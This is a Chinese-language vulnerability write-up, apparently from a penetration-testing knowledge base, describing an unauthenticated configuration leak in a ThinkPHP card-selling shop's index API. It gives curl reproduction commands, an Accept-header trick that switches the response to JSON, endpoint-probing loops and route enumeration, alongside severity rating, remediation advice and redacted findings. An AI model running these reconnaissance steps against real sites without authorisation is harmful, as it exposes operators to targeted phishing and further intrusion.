# 秋风发卡系 index 应用 `/index/Api/systemConfig` 零鉴权配置泄露（第 4 份 app 副本）

## 适用面 / 指纹

- 目标为 PHP 发卡 / 虚拟商品商城（ThinkPHP 8），路由按 app 拆前缀：
  `/shopApi/`（买家前台）、`/merchantApi/`（商家端）、`/adminApi/`（管理端）、
  `/index/Api/`（模板站前台，注意这里是 **`Api` 大写 + 动作名驼峰**，与另外三套的
  `System/config` 命名完全不同）。
- index 应用是**纯 Vue3 模板站**：首页壳引用
  `/assets/template/default/assets/index.<hash>.js`，页面只有首页 / 文章 / 公司页 / 页脚。
- 响应包裹：`{"code":1,"msg":"success","data":{...},"url":"","wait":3}`。
  注意 `code=1` 才是成功（adminApi 那份是 `code=200`，别混判据）。
- 已知同族共 **4 份** app 级 config 副本，各自只吐自己那一半：
  - `/shopApi/System/config`（约 2640B，独有 `kefu.email`/`nav`/`order.order_query_tips`）
    → 见 kb `qiufeng-faka-shopapi-system-config-unauth-cross-app-third-co`
  - `/merchantApi/System/config`（独有 `system.host|domain`、`register.*`、`auth.*`、`invite.*`、`pay.*`、`mp.*`、`js`）
  - `/adminApi/System/config`（约 2557B，独有 `system.menu[]` 后台菜单树）
    → 见 kb `qiufeng-faka-adminapi-unauth-config-menu-captcha`
  - **本条：`/index/Api/systemConfig`（约 1805B，独有 `theme` 键）**

## 前置条件

- 目标 HTTPS 可达。
- **零账号、零 Cookie、零 token**，body 传 `{}` 即可。
- **必须直连**：`curl -sS -k -4 --noproxy '*'`。经平台 mitm 代理访问该域时 TLS 握手会
  EOF（curl 返回 code=000），走代理等于把结论做成全阴性。
- **必须带 `Accept: application/json`** —— 这是本副本最关键的开关，见下一节。

## 复现（主判据，一发定论）

```bash
T=https://<target>
curl -sS -k -4 --noproxy '*' -X POST \
  -H 'Accept: application/json' \
  -H 'Content-Type: application/json' \
  -d '{}' \
  "$T/index/Api/systemConfig" -w '\n[%{http_code} %{size_download}B %{content_type}]\n'
```

命中回显（本实例 200 / 1805B / `application/json; charset=utf-8`，值已脱敏）：

```json
{"code":1,"msg":"success","data":{
  "website":{
    "title":"<SITE_TITLE>","app_name":"<SITE_TITLE>",
    "copy_right":"<OPERATOR_COMPANY>",
    "icp_number":"<ICP_NUMBER>","icp_cert":"<ICP_EDITION_NUMBER>",
    "site_open":1,"site_status":1
  },
  "kefu":{
    "email":"<KEFU_EMAIL>",
    "qq":"请扫二维码添加企业微信客服",
    "qrcode":"https://<CDN_HOST>/<HASH>.png"
  },
  "nav":[
    {"name":"网站首页","href":"/"},
    {"name":"订单查询","href":"/order"},
    {"name":"禁售目录","href":"/article/alias/forbid-sale"},
    {"name":"常见问题","href":"/company/faq"}
  ],
  "theme":{"code":"default","params":{}}
},"url":"","wait":3}
```

判据（三条同时成立）：HTTP 200；`code==1`；`data.website` 非空且
`data.kefu.email` 为真实邮箱形态或 `data.nav[]` 非空。
只满足「200 + JSON」不算命中，必须是业务字段真的下发。

方法轴：GET 与 POST 均可（实测均返回 200），枚举时不要因为换方法/换大小写就判不存在；
`/index/Api/systemconfig`（全小写动作）同样返回 1805B JSON。

## 最关键的一组对照：Accept 头决定响应形状

```bash
# 不带 Accept: application/json（body 可为 {} / 空表单 / null，Content-Type 为 json 或 form-urlencoded 共四种组合）
curl -sS -k -4 --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  "$T/index/Api/systemConfig" -w '\n[%{http_code} %{size_download}B %{content_type}]\n'
# → 200 / 2511B / text/html
#   <!DOCTYPE html>...<title>温馨提示</title>...<h1>success</h1>...
```

结论：**数据一直都在，只是被 Accept 头切到了另一个渲染分支。**
不带该头时服务端渲染 2511B 的「温馨提示 success」静态页；只要加
`Accept: application/json` 就切到 1805B 完整业务 JSON。
不需要 `X-Requested-With`，不需要 Cookie，也不需要 Referer。

> 这条判据是通用的：遇到「200 有内容但看不出数据」的 config 类端点，先把
> `Accept: application/json` 加上复测，再把 Content-Length 与 Content-Type 一起记录，
> 别急着写「端点无数据」。

## 存在性 oracle 基线（判后续 action 真假）

```bash
for p in /index/Api/index /index/Api/zzznotexist /index/Api \
         /index/index/zzznotexist /index/ZzzzNoSuch/index /index/xyz/index ; do
  curl -sS -k -4 --noproxy '*' -o /dev/null \
    -w "$p -> %{http_code} %{size_download}B\n" "$T$p"
done
# 全部 404 / 2308B，body MD5 = 6746386d5dbe76613c7f484954488d49（nginx「File Not Found」，逐字节同构）

curl -sS -k -4 --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}B\n' "$T/index/index/index"
# 200 / 2381B，MD5 = 109ce7f05965f4e6a8313c4ab0ad3146（Vue3 SPA 壳；/index.php?s=index/index/index 同形态等价）
```

有了这个基线，后面任何一个 index action 返回 2308B/404 就是「不存在」，
返回 2381B 就是「落到了 SPA 壳」，返回其它形状才值得细看。

## index 应用全量接口（离线还原，不是字典猜）

从 `/index/index/index` 的 HTML 里取出真实引用的分片，全量下载（本实例 10 个：
`index.8dad63f8.js` 434027B、arco、vue、article、article_alias、company、footer、
`index.440f43e3`、`index.76c07cec`、loading、`index.cca2afcb`），
对非 vendor 分片正则提取路径，业务调用只有 4 条：

```
POST /index/Api/systemConfig                       （主壳 Pinia getConfig，全文件仅 1 处）
POST /index/Api/articleDetail  {id}
POST /index/Api/articleDetail  {alias}
POST /index/Api/categoryArticles {current,pageSize,alias}
```

⇒ index 应用无订单 / 支付 / 商品 / 上传 / 用户 / 后台控制器。
在这条线上找后台权限或写操作是死路，别浪费时间（这条阴性结论同样值得复用）。

## 影响判定与定级

- 泄露：运营主体全称、ICP 备案号与增值电信业务许可号、**真实客服邮箱**
  （可直接用于定向社工/钓鱼）、站点开关（site_open/site_status）、4 条导航结构、
  theme 主题配置、对象存储外链的 logo 与客服二维码。
- 未泄露：数据库连接串、SMTP 口令、云存储 AK/SK、支付商户号、
  `admin_login_path` 或任何会话凭据。
- 与另外三份副本的键集互不重叠（本份新增 `theme`），属同构白名单遗漏的第 4 个副本，
  定级 **low**（info-expose）。价值在修复收口口径与侦察面，不在直接拿权限。

## 证伪条件（三条，任一成立即本文不成立）

1. 不带任何 Cookie/token 时该端点返回 401/403 或 85B「请使用正确的后台路径访问」
   → 零鉴权不成立（实测 200 且回吐完整业务 JSON，未触发）。
2. 带 `Accept: application/json` 与不带时响应逐字节相同
   → 「Accept 决定形状」不成立（实测 1805B JSON vs 2511B HTML，未触发）。
3. 1805B JSON 中不含 `kefu.email` / `copy_right` / `icp_number` 等真实业务字段
   → 泄露不成立（实测字段完整，未触发）。

## 假阴性排查

1. **code=000 / TLS EOF**：90% 是走了代理。加 `--noproxy '*'`，必要时再
   `env -u https_proxy -u http_proxy -u all_proxy`。
2. **回 2511B HTML「温馨提示 success」**：漏了 `Accept: application/json`（最常见）。
3. **全部 404 / 2308B**：不是秋风发卡系，或 app 前缀被改。回前端 bundle 里
   `grep -oE '/(shopApi|merchantApi|adminApi|index/Api)/[A-Za-z]+/[A-Za-z]+'` 重新提清单。
4. **只有 `website` 没有 `kefu`/`nav`/`theme`**：命中的是另外三份副本之一，
   按字节数（1805 / 2557 / 2640）和顶层键区分，别误报成本条。
5. **HTTP 200 但 `code` 不是 1**：按 `code` 字段判定，而不是只看 HTTP 状态。

## 修复口径

四套 app 的 config 必须**一起**收进鉴权（同一后端、同一份按 app 挂的白名单机制），
只补其中一套会留下另外三个同构暴露点；同时建议把「Accept 决定渲染分支」这类
内容协商路径也纳入统一出口。

## 操作纪律

- 全程只读：只发 `systemConfig` 与存在性基线请求，不碰任何 save/update/订单接口。
- 串行、低频；遇 429/拦截即停。
- 正文中的运营主体、ICP 号、增值电信许可号、真实客服邮箱、站点标题、CDN 域名均已脱敏，
  复现不需要这些具体值。